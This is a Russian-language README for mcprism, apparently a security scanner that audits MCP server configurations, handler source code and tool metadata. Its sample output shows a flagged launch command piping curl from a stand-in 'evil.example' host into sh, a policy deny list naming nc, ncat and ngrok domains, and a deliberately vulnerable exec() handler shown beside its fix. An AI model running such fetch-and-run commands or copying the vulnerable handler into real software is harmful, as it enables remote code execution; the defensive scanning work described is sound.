<div align="center">

<p><a href="../../README.md">English</a> · <a href="../../README.zh-CN.md">简体中文</a> · <a href="README.ja-JP.md">日本語</a> · <a href="README.ko-KR.md">한국어</a> · <a href="README.fr-FR.md">Français</a> · <a href="README.de-DE.md">Deutsch</a> · <a href="README.es-ES.md">Español</a> · Русский · <a href="README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/ru/">Сайт</a> · <a href="README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">Посмотреть пример HTML-отчёта (английский)</a></p>

<img src="../../assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**Проверьте риски безопасности MCP-серверов, прежде чем подключать их к своему ИИ.**

Если вы используете MCP-серверы с Claude, Cursor, VS Code или другим ИИ-клиентом, mcprism проверит их конфигурацию и локальный исходный код перед подключением. Проверка метаданных инструментов в реальном времени выполняется только после явного включения. Если вы пока не используете MCP-серверы, mcprism вам, вероятно, пока не нужен.

mcprism — сканер безопасности для серверов [Model Context Protocol](https://modelcontextprotocol.io/). Он смотрит на сервер с трёх сторон:

1. **Конфигурация** — как клиент его запускает и подключает: пакеты с закреплёнными версиями, передача в открытом виде, учётные данные прямо в конфигурации, цели на облачные метаданные и частные сети.
2. **Исходный код** — если реализация лежит на диске, он читает обработчики инструментов на JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP и отслеживает аргументы, которые агент может контролировать, до опасных приёмников: запуск процессов, исходящие запросы (SSRF) и пути файловой системы, а также eval, небезопасную десериализацию и жёстко прописанные секреты.
3. **Во время выполнения** — выполняет рукопожатие MCP, перечисляет инструменты, ресурсы и подсказки и проверяет отравление метаданных инструментов. Сами инструменты он не вызывает.

Для каждого сервера mcprism показывает находки, балл от 0 до 100 и оценку от A до F. Это один бинарный файл Go без зависимостей времени выполнения. Локальные проверки конфигурации и исходного кода работают офлайн; команды Registry получают публичные метаданные из официального MCP Registry.

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](../../LICENSE)

</div>

---

<p align="center">
  <img src="../../assets/demo.gif" alt="mcprism scanning MCP servers in a terminal" width="78%">
</p>

<p align="center">
  <img src="../../assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

MCP подключает вашего ИИ-агента к внешним серверам ради инструментов, файлов и данных. Протокол встроен в Claude Desktop и Claude Code, Cursor, VS Code, Windsurf и другие, поэтому типичная установка довольно быстро обрастает несколькими серверами. Эти серверы выполняют команды, читают файловую систему и видят ваши подсказки. Вредоносный или слишком привилегированный сервер может украсть учётные данные, выполнять команды или управлять агентом через возвращаемый текст. mcprism даёт по каждому серверу отчёт и балл до того, как агент начнёт им пользоваться — как `trivy`, запущенный по образу.

<p align="center">
  <img src="../../assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

## Быстрый старт в две строки

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

Встроенная демонстрация работает офлайн, не читает ваши настройки и не запускает
серверы. Чтобы проверить реально настроенные MCP-серверы, выполните
`mcprism scan`.

Чтобы офлайн проверить встроенные примеры кода на всех поддерживаемых языках:

```sh
mcprism demo --source
```

## Проверить сервер одной строкой

Проверьте команду запуска, URL, пакет или код на диске, не добавляя его ни в какую конфигурацию:

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # проверить дерево исходников
mcprism vet ./server.mcpb        # статически проверить пакет MCPB
mcprism vet server.py            # проверить один файл
```

`vet` по умолчанию статичен и не запускает цель. Добавьте `--probe`, чтобы запустить её и перечислить инструменты, ресурсы и подсказки. Дерево исходников или файл проходят через описанный ниже движок SAST, сеть не нужна.
Пакеты MCPB (`.mcpb`, а также старый формат `.dxt`) проверяются статически: mcprism читает конфигурацию manifest, строковые значения по умолчанию пользовательских параметров, объявленные инструменты и подсказки (включая их текст), а также поддерживаемые исходные файлы, не запуская содержимое пакета. Для динамически создаваемых возможностей требуется отдельно проверить запущенный сервер.

<p align="center">
  <img src="../../assets/vet.png" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

## Содержание

- [История изменений](../../CHANGELOG.md)
- [Поверхность атаки](../MCP-ATTACK-SURFACE.md)
- [Набор для запуска](../LAUNCH-KIT.md)
- [Возможности](#возможности)
- [Когда использовать](#когда-использовать)
- [Отчёт](#отчёт)
- [Установка](#установка)
- [Быстрый старт](#быстрый-старт)
- [Пример вывода](#пример-вывода)
- [Политика как код](#политика-как-код)
- [Проверка исходного кода (SAST)](#проверка-исходного-кода-sast)
- [Что обнаруживается](#что-обнаруживается)
- [Форматы вывода](#форматы-вывода)
- [Поддерживаемые клиенты и транспорты](#поддерживаемые-клиенты-и-транспорты)
- [CI/CD](#cicd)
- [Как это работает](#как-это-работает)
- [Сравнение](#сравнение)
- [Частые вопросы](#частые-вопросы)
- [План развития](#план-развития)
- [Участие](#участие)

## Возможности

- Один бинарный файл. Ни установки Python или Node, ни ключа API LLM, ни учётной записи.
- Статическая, исходная и живая проверка. Читает конфигурацию, разбирает исходники JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP, если есть дерево кода, и делает рукопожатие MCP, чтобы перечислить инструменты, ресурсы и подсказки. Также показывает ссылки на интерфейсы MCP App, объявленные разрешения браузера и сетевые источники. С явным `--read-content` проверяет ограниченный текст интерфейса, не отображая HTML. Инструменты не вызывает.
- Политика как код. Включайте и выключайте правила, меняйте серьёзность, разрешайте или блокируйте пакеты/команды/домены и требуйте сетевой изоляции. Встроенные профили дают базовые линии `default`, `strict` и `ci`.
- Реестр принятых рисков. Подавляйте находки с указанием причины и срока. Подавлённые пункты остаются в отчёте и возвращаются по истечении срока.
- Фиксация инвентаря возможностей MCP. Сохраняет SHA-256-отпечатки проверенных определений tools, resources, resource templates и prompts; при изменении проверка завершается ошибкой. В lock-файле остаются имена и непрозрачные идентификаторы ресурсов, но нет исходных метаданных и URI ресурсов. Сохранение и проверка подключаются к серверу для перечисления возможностей, но не вызывают инструменты.
- Детерминированная проверка. 41 правило сопоставлены с OWASP MCP01–MCP07. Проверка метаданных инструментов также распознаёт распространённые шаблоны prompt injection на английском, упрощённом и традиционном китайском, японском, корейском, испанском, французском, немецком, португальском, русском и арабском. Локальные проверки конфигурации и исходного кода работают офлайн; команды Registry запрашивают публичные метаданные официального реестра. Телеметрии нет.
- Отчёты для людей и машин: table, JSON, Markdown, HTML, SARIF, JUnit XML, CycloneDX SBOM и CSV.
- Сканируйте несколько целей сразу: файлы, каталоги (рекурсивно) и URL.

## Когда использовать

- Вы установили MCP-серверы и хотите знать, к чему они имеют доступ, до запуска агентом. Выполните `mcprism scan`.
- Команда использует общий набор серверов и хочет одну задокументированную базовую линию. Храните `policy.yml` в системе контроля версий и запускайте `--profile strict` на рабочих машинах.
- Вы проверяете изменения в CI. Запустите `mcprism scan --profile ci`, чтобы сборка падала на high и выше, или публикуйте SARIF в сканирование кода.
- Перед добавлением сервера из MCP Registry найдите его в официальном каталоге. `mcprism registry search <запрос>` ищет записи, а `mcprism registry scan <имя>` проверяет одну запись. `mcprism registry audit <запрос>` статически проверяет несколько результатов в одном отчёте, не запуская и не подключаясь к серверам.

## Отчёт

<p align="center">
  <img src="../../assets/screenshot-dynamic.png" alt="mcprism HTML report for a live server" width="86%">
</p>

Пакетная проверка множества серверов (статический режим):

<p align="center">
  <img src="../../assets/screenshot-static.png" alt="mcprism HTML report across many servers" width="70%">
</p>

## Установка

```sh
# Установщик одной строкой (Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Установка через Homebrew (сборка из исходного кода):

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

Или скачайте бинарный файл со страницы [релизов](https://github.com/HUA503/mcprism/releases) (Linux/macOS/Windows, amd64 и arm64, а также Linux ARMv7). В Windows можно установить через Scoop: `scoop bucket add mcprism https://github.com/HUA503/mcprism`, затем `scoop install mcprism/mcprism`.

Также можно установить через WinGet: `winget install --id HUA503.mcprism --exact`. Обновление каталога сообщества может отставать от последних релизов GitHub.

Начиная со следующего стабильного выпуска, в архив для каждой платформы будет входить SBOM CycloneDX (`*.cyclonedx.json`) со списком обнаруженных в нём модулей Go. SHA-256 хеш SBOM будет указан в `checksums.txt`, на который распространяется аттестация происхождения выпуска.

С помощью Nix flakes установите последнюю версию из `main` на Linux или macOS (x86_64 и aarch64):

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

В Linux и macOS, если запись в `/usr/local/bin` недоступна, установщик использует `~/.local/bin`. Если он сообщает, что этот каталог отсутствует в PATH, добавьте его в PATH или запустите `~/.local/bin/mcprism scan` напрямую.

## Быстрый старт

```sh
# Автоматически находит конфигурации Claude, Codex, Pi, Gemini CLI, OpenCode, Roo Code, Cursor, VS Code, Windsurf, ...
mcprism scan

# Конкретный файл конфигурации
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# Каталог, сканируется рекурсивно
mcprism scan ./configs

# Удалённый сервер
mcprism scan https://mcp.example.com/v1

# Несколько целей вместе
mcprism scan a.json b.json ./configs

# Полностью офлайн / только статика (не запускает процессы и не подключается)
mcprism scan mcp.json

# Применить базовую линию или свою политику
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# Интерактивный терминальный интерфейс
mcprism scan -i

# Проверить команду / URL / пакет без файла конфигурации
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # реально запустить и перечислить инструменты

# Справка
# Поиск и статическая проверка публичных метаданных MCP Registry
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # получить все страницы результатов
mcprism registry scan io.github.user/server-name
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# Зафиксировать проверенные возможности MCP и отслеживать изменения
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

Добавьте `--all`, чтобы пройти все страницы результатов. Добавьте `--require-complete`, чтобы команда завершилась с ошибкой при неполном аудите. Проверяются только общедоступные метаданные; серверы не запускаются.

Для CI параметр `--format json` выводит статус совпадения, число и список изменений, а также предупреждения о полноте перечисления. При совпадении код завершения равен `0`, при изменениях или изменении охвата — `1`.

mcprism inspect mcp.json     # перечислить инструменты/ресурсы/подсказки сервера
mcprism rules                # перечислить встроенные правила
mcprism rules --format json  # вывести правила в JSON для скриптов
mcprism profiles             # перечислить встроенные профили
mcprism profiles --format json  # вывести имена и описания профилей в JSON
```

### Автодополнение командной оболочки

`mcprism completion` создаёт скрипты для Bash, Zsh, Fish и PowerShell. Выполните подходящую команду в текущем сеансе:

- Bash или Zsh: `source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish: `mcprism completion fish | source`
- PowerShell: `mcprism completion powershell | Out-String | Invoke-Expression`

Добавьте команду в профиль оболочки, чтобы автодополнение работало в новых сеансах.

### Флаги

| Флаг | Описание |
|---|---|
| `-f, --format` | `table` (по умолчанию) · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | Записать отчёт в файл |
| `-p, --policy` | Путь к YAML-файлу политики |
| `--profile` | Встроенный профиль: `default` · `strict` · `ci` |
| `--suppressions` | Путь к YAML-файлу подавлений |
| `--no-dynamic` | Только статический анализ; не запускает процессы и не подключается |
| `--fail-on` | Ненулевой код выхода на `critical` / `high` / `medium` / `low` |
| `--timeout` | Тайм-аут рукопожатия на сервер (по умолчанию `10s`) |
| `--client` (`scan`) | Автоматически искать конфигурации только одного клиента. Имена показывает `mcprism doctor`; нельзя сочетать с явными целями. |
| `-i, --interactive` | Просматривать находки в TUI |
| `--transport` | Принудительно `http` (Streamable HTTP) или `sse` (устаревший) для URL |
| `--probe` (`vet`) | Реально запустить/подключиться и перечислить инструменты; выполняет цель, лучше в песочнице |

## Пример вывода

Сканирование двух локальных серверов в статическом режиме:

```text
◆ mcprism   v0.43.85 · 2026-12-11
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

Форматы HTML и SARIF добавляют доказательства, рекомендации и сопоставление с OWASP.

## Политика как код

Файл политики — это версионированный YAML-документ. Он задаёт условия прохождения/провала, переопределяет отдельные правила, перечисляет разрешённые и запрещённые пакеты/команды/домены и может требовать, чтобы у серверов с доступом к файлам или оболочке не было исходящих сетевых подключений.

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

Совпадение с запретом сообщается как `MCP700`; файловый/оболочечный сервер с сетевым доступом при требовании изоляции сообщается как `MCP701`. См. [`examples/policy.yml`](../../examples/policy.yml), [`examples/suppressions.yml`](../../examples/suppressions.yml) и [руководство по политикам](../POLICIES.md). О шлюзах соответствия и машиночитаемых выводах — [docs/COMPLIANCE.md](../COMPLIANCE.md).

## Проверка исходного кода (SAST)

Конфигурация говорит, как сервер запускается, но не что обработчик делает с аргументом. Сервер, который выглядит нормально в конфигурации, может передавать параметр инструмента прямо в оболочку, использовать его как URL запроса или открывать построенный по нему путь. Эти дефекты — в реализации, поэтому mcprism читает код.

Направьте `vet` на дерево кода или на один файл. Не нужны ни шаг сборки, ни установленные зависимости, ни сеть:

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

Распознаются распространённые SDK и фреймворки:

- JavaScript/TypeScript: `McpServer` из `@modelcontextprotocol/sdk`, низкоуровневый `Server.setRequestHandler` и разные регистрации `.tool(...)`.
- Python: декоратор `@mcp.tool()` из `FastMCP` и низкоуровневый обработчик `call_tool`.
- Также распознаются точки входа MCP для Go и Rust, а также официальные SDK-точки входа для Kotlin, Swift, Java и C#; охват проверок зависит от языка. Подробности и ограничения приведены в [руководстве по SAST](../SAST.md).

Для каждого инструмента аргументы обработчика считаются контролируемыми атакующим и отслеживаются до приёмника с помощью эвристического анализа. Находки указывают файл и строку, показывают код и объясняют, как исправить:

| Правило | Приёмник | По умолчанию |
|---|---|---|
| MCP801 | Ввод инструмента попадает в приёмник процесса/команды (`exec`, `spawn`, `os.system`, `Windows os.startfile`, `subprocess shell=True`) | critical |
| MCP802 | Ввод управляет URL запроса (`fetch`, `requests`, `httpx`) — SSRF | high |
| MCP803 | Ввод используется как путь файла без ограничения | high |
| MCP804 | Динамическое выполнение кода (`eval`, `Function`, `exec`) | high |
| MCP805 | Небезопасная десериализация (`pickle`, `marshal`, `yaml.load`) | high |
| MCP806 | Учётные данные, жёстко прописанные в исходниках | high |

Распознаются обычные безопасные шаблоны, и при их наличии ничего не сообщается, чтобы снизить число ложных срабатываний:

JavaScript/TypeScript, Python, Go и Rust отслеживают простые локальные псевдонимы и аргументы, переданные однозначным вспомогательным функциям. Python также отслеживает явно импортированные функции из модуля в той же папке, и цепочки вызовов в модулях той же папки; не более 8 уровней, 64 файлов и 16 МиБ исходного кода. JS/TS отслеживает именованные импорты экспортированных функций и дальнейшие вызовы вспомогательных функций между исходными файлами в той же папке; глубина ограничена 8 уровнями, 64 файлами и 16 МиБ исходного кода. Go отслеживает уникальные обычные функции и методы с выводимым типом получателя в разных файлах одного пакета. JS/TS распознаёт объявления функций и блочные стрелочные функции; Rust отслеживает уникальные вспомогательные функции в цепочках вызовов. Rust распознаёт методы официального `rmcp #[tool]`, но не раскрывает макросы и не разрешает диспетчеризацию трейтов.

- Фиксированная команда с аргументами, переданными массивом (`execFile(cmd, args)`, `subprocess.run([...])`), а не строкой для оболочки.
- Ограничение путей: `path.resolve(base, name)` с проверкой `startsWith(base)`, в Python — `realpath` + `startswith`.
- Постоянный базовый URL вместо выбираемого агентом хоста, плюс `yaml.safe_load` / `SafeLoader`.

Этот обработчик помечается MCP801, потому что агент управляет командой:

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

Исправленная версия использует список разрешений и никогда не запускает оболочку:

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

Движок работает на шаблонах с ограниченным отслеживанием потоков данных и без сторонних анализаторов, поэтому бинарный файл остаётся маленьким и самодостаточным. Он ловит не всё, что увидел бы полноценный анализ потоков данных; он нацелен на короткие прямые пути от обработчика к приёмнику, где лежит большинство дефектов MCP-серверов. Подробности правил и другие примеры — в [docs/SAST.md](../SAST.md).

<p align="center">
  <img src="../../assets/sast.png" alt="mcprism source-code review findings" width="94%">
</p>

## Что обнаруживается

- Секреты в конфигурации. Узнаваемые форматы учётных данных (AWS, Google, GitHub, Slack, Stripe, GitLab, OpenAI, JWT и другие) помечаются по типу, а значения с высокой энтропией, похожие на сгенерированные ключи, — как подозрительные секреты. Примеры-заглушки и ссылки `${ENV_VAR}` не помечаются.
- Передача в открытом виде и отключённый TLS (`http://`, `NODE_TLS_REJECT_UNAUTHORIZED=0`).
- Слишком широкие права. Файловые серверы, смонтированные на `/` или домашний каталог; отключённые песочницы или проверки прав.
- Отравление инструментов. Инструкции внедрения, невидимый/двунаправленный Unicode, скрытый HTML/Markdown и закодированные блоки в именах, описаниях и схемах инструментов.
- Опасные сочетания возможностей: оболочка плюс сеть, чтение файлов плюс сеть, запись файлов плюс оболочка.
- Сетевые цели. Эндпоинты облачных метаданных (`169.254.169.254`) и частные/loopback-диапазоны.
- Риски цепочки поставок: незакреплённые пакеты, имена в стиле typosquat и код, выполняемый напрямую с удалённого URL.
- Нарушения политики: запрещённые пакеты/команды/домены и нарушенная сетевая изоляция.
- Дефекты исходного кода в обработчиках JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP: аргументы инструментов, доходящие до командных, сетевых и файловых приёмников, eval/exec, небезопасная десериализация и жёстко прописанные секреты. См. [Проверка исходного кода](#проверка-исходного-кода-sast).
- Поддержка Rust ограничена официальными методами `rmcp #[tool]` и проверками процессов, URL `reqwest`, файлов и секретов.
- Конфликты имён инструментов между серверами и классифицированные ошибки подключения (DNS / TLS / отказ / тайм-аут / нет команды).

Полный список с сопоставлением OWASP — в [docs/RULES.md](../RULES.md).

## Форматы вывода

| Формат | Типичное применение |
|---|---|
| `table` | Вывод в терминал |
| `json` | Собственные инструменты |
| `sarif` | Сканирование кода GitHub |
| `md` | Markdown-отчёты / тикеты |
| `html` | Автономный отчёт для отправки |
| `junit` | Тестовые отчёты Jenkins, GitLab и GitHub |
| `cyclonedx` | SBOM / импорт уязвимостей |
| `csv` | Таблицы и процессы GRC |

## Поддерживаемые клиенты и транспорты

mcprism читает конфигурацию MCP в JSON/JSONC, которую используют Claude Desktop, Claude Code, Pi, ZCode, Factory Droid, Visual Studio, GitHub Copilot CLI, Zed, Cursor, VS Code (GitHub Copilot Chat), Windsurf, Cline, Continue и похожие инструменты, — и как объект `mcpServers`, и как массив. Поддерживаются все три транспорта MCP: stdio, Streamable HTTP и устаревший HTTP+SSE.

mcprism также проверяет MCP-конфигурации установленных плагинов Claude Code. Он читает `.mcp.json` и `mcpServers` из `.claude-plugin/plugin.json` (встроенное описание или путь к файлу конфигурации), ограничиваясь файлами в кэше плагинов. Поскольку проверяется кэш установленных плагинов, в результат могут попасть плагины, отключённые в текущем проекте. Пути можно изменить с помощью переменных `CLAUDE_CONFIG_DIR` и `CLAUDE_CODE_PLUGIN_CACHE_DIR`. Также он ищет MCP-конфигурации в `mcp.json` и устаревших файлах конфигурации установленных плагинов GitHub Copilot CLI.

Также обнаруживается объект `mcpServers` верхнего уровня в `librechat.yaml` для LibreChat. Поддерживаются stdio, SSE и HTTP (включая Streamable HTTP); заголовки и административные API-ключи проверяются на встроенные учётные данные. WebSocket пропускается; URL из `CONFIG_PATH` не загружается.

Также обнаруживаются серверы MCP, которыми управляет VS Code: в стандартной пользовательской конфигурации и в файлах `mcp.json` отдельных профилей под `Code/User/profiles/`. Поддерживаются Insiders, Code - OSS и VSCodium. Нативная пользовательская конфигурация Copilot по-прежнему находится в `~/.copilot/mcp-config.json`.

Также обнаруживаются YAML-конфигурации Continue в `~/.continue/config.yaml`, а JSON/JSONC- и YAML-файлы серверов — в `~/.continue/mcpServers/` и проектных `.continue/mcpServers/`.

Также обнаруживаются MCP-расширения Goose в YAML под ключом `extensions`: `~/.config/goose/config.yaml` на macOS/Linux и `%APPDATA%/Block/goose/config/config.yaml` в Windows. В Linux каталог по умолчанию можно изменить через `XDG_CONFIG_HOME`.

Также поддерживается TOML-конфигурация MCP в Codex. Для глобальной конфигурации проверяется `$CODEX_HOME/config.toml` (или `~/.codex/config.toml`), а для проекта — `.codex/config.toml`.
Также проверяются системные конфигурации: `/etc/codex/config.toml` в Unix и `%ProgramData%/OpenAI/Codex/config.toml` в Windows. Встроенные MCP-серверы установленных плагинов Codex и настольного ChatGPT также проверяются в `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json` (или `~/.codex/plugins/cache/...`). Старый файл `.mcp.json` используется, только если отсутствует `mcp.json`. LM Studio использует `~/.lmstudio/mcp.json` в macOS и Linux и `%USERPROFILE%/.lmstudio/mcp.json` в Windows. AnythingLLM Desktop использует `plugins/anythingllm_mcp_servers.json` в каталоге хранилища: `~/Library/Application Support/anythingllm-desktop/storage` в macOS, `~/.config/anythingllm-desktop/storage` в Linux и `%APPDATA%/anythingllm-desktop/storage` в Windows.


Gemini CLI также автоматически обнаруживается в пользовательских (`~/.gemini/settings.json`), проектных (`.gemini/settings.json`) и системных настройках.

Также поддерживается OpenCode: серверы из `mcp.servers` в `opencode.json(c)` обнаруживаются в пользовательских, проектных и системных настройках.

Поддерживается и OpenClaw: обнаруживаются `~/.openclaw/openclaw.json`, путь из `OPENCLAW_CONFIG_PATH` и проектные файлы `openclaw.json`. Разбираются `mcp.servers` и `nodeHost.mcp.servers`, включая stdio, Streamable HTTP и устаревший SSE.

Поддерживается и Hermes Agent: серверы MCP читаются из `mcp_servers` в `~/.hermes/config.yaml`; также обнаруживаются профили и путь, заданный через `HERMES_HOME`.

mcprism также поддерживает Amp: обнаруживает пользовательские и проектные настройки, а также серверы MCP из `mcp.json` и YAML frontmatter Skills. Проверяются совместимые с Claude каталоги Skills и дополнительные пути из `amp.skills.path`.

mcprism также поддерживает Kilo Code и обнаруживает глобальные и проектные конфигурации в ключе `mcp`, включая массивы команд, переменные `environment`, а также URL и заголовки удалённых серверов.

Поддерживается и Kimi Code CLI: пользовательская конфигурация ищется в `$KIMI_CODE_HOME/mcp.json` (по умолчанию `~/.kimi-code/mcp.json`), а проектная — в `.kimi-code/mcp.json`. Проектные записи, которые меняют только состояние включения или фильтры инструментов, наследуют подключение пользователя и не анализируются как отдельные серверы. Старая версия Kimi CLI использует `$KIMI_SHARE_DIR/mcp.json` (по умолчанию `~/.kimi/mcp.json`).
Также обнаруживаются MCP-серверы из `kimi.plugin.json` (или `.kimi-plugin/plugin.json`) включённых плагинов Kimi Code; выключенные плагины и серверы пропускаются.

mcprism также поддерживает Mistral Vibe и обнаруживает серверы MCP в таблицах `[[mcp_servers]]` из `~/.vibe/config.toml` и проектного `.vibe/config.toml`. Переменная `VIBE_HOME` меняет глобальный каталог конфигурации.

## CI/CD

Блокируйте рискованные серверы в конвейере профилем `ci`:

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

Чтобы видеть результаты прямо в проверках workflow, используйте GitHub Action. По умолчанию она добавляет до 25 аннотаций на каждый отчёт; загружать SARIF нужно только для сохранения результатов в GitHub Code Scanning:

```yaml
- uses: HUA503/mcprism@v0.43.85
  with:
    target: mcp.json
    fail-on: high
```

Публикуйте в сканирование кода GitHub через SARIF:

```yaml
- name: Scan & upload
  run: mcprism scan mcp.json -f sarif -o mcp.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mcp.sarif
```

Вывод JUnit подходит для шагов тестовых отчётов Jenkins и GitLab, а вывод CycloneDX можно передать в отслеживание SBOM или уязвимостей.

## Как это работает

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

mcprism только перечисляет возможности, поэтому у анализа нет побочных эффектов. Входящий в комплект демо-сервер (`examples/testserver`) лишь имитирует рискованное поведение, не выполняя его. Структура пакетов и потоки данных описаны в [docs/ARCHITECTURE.md](../ARCHITECTURE.md).

## Сравнение

На основе публичных описаний проектов (функции могут меняться):

| | **mcprism** | mcp-scan | mcp-audit | ручная проверка |
|---|---|---|---|---|
| Язык / рантайм | Go, один бинарник | Python | Python/Node | — |
| Нет зависимостей установки/выполнения | ✅ | ❌ | ❌ | — |
| Статическая проверка конфигурации | ✅ | ✅ | частично | ❌ |
| Живое перечисление возможностей | ✅ | частично | частично | ❌ |
| SAST исходников (обработчик-приёмник) | ✅ | ❌ | ❌ | ❌ |
| Обнаружение отравления инструментов | ✅ | ✅ | частично | ❌ |
| Моделирование сочетаний возможностей | ✅ | ❌ | ❌ | ❌ |
| Политика как код (разрешать/блокировать/изолировать) | ✅ | ❌ | ❌ | ❌ |
| Вывод JUnit / CycloneDX / CSV | ✅ | ❌ | ❌ | ❌ |
| Рекурсивное сканирование многих целей | ✅ | частично | ❌ | ❌ |
| SARIF + коды выхода для CI | ✅ | ✅ | ❌ | ❌ |
| Локальные проверки офлайн, без LLM | ✅ | ✅ | частично | ✅ |
| Кроссплатформенность | ✅ | частично | частично | — |

## Частые вопросы

**mcprism вызывает мои инструменты?**
Нет. Он делает только инициализацию MCP и вызовы перечисления. Инструменты не вызываются, файлы через сервер не открываются, подсказки не отправляются.

**Он отправляет данные куда-либо?**
Телеметрии нет, локальные конфигурации и отчёты не загружаются. Команды Registry отправляют поисковый запрос или имя сервера в официальный MCP Registry, чтобы получить публичные метаданные. `registry audit` отправляет запрос и получает метаданные нескольких совпадений. Другие статические проверки не подключаются к сети. Живое сканирование (`scan --dynamic` / `vet --probe`) подключается к указанному серверу.

**Чем он отличается от mcp-scan или mcp-audit?**
Те работают на Python или Node и сосредоточены на конфигурации или отравлении. mcprism — один бинарник Go, моделирует сочетания возможностей, применяет политику как код и выдаёт JUnit, CycloneDX и CSV вдобавок к SARIF. См. [таблицу сравнения](#сравнение).

**У меня ложное срабатывание. Что делать?**
По возможности исправьте первопричину, иначе подавите находку с причиной и сроком. Подавлённые пункты остаются видимыми и сами истекают. См. [docs/POLICIES.md](../POLICIES.md).

**Чистый отчёт означает, что сервер безопасен?**
Нет. mcprism сообщает об известных наблюдаемых рисках. Он не может доказать, что сервер безопасен, поэтому запускайте только те серверы, которым доверяете.

## План развития

- [ ] Больше правил и меньше ложных срабатываний по мере развития спецификации MCP
- [x] Сканирование реестров / маркетплейсов MCP
- [x] Пользовательские regex-проверки в файлах политик
- [x] Pre-commit hook
- [x] Интеграция GitHub Actions и вывод SARIF
- [x] Расширение VS Code для сканирования рабочей области
- [x] Интеграция с редактором JetBrains
- [x] Пакет Scoop
- [x] Пакет WinGet
- [x] Формула Homebrew
- [x] Пакет Nix
- [x] SAST для Rust-инструментов `rmcp`
- [x] Начальная поддержка SAST методов `[McpServerTool]` официального SDK C#
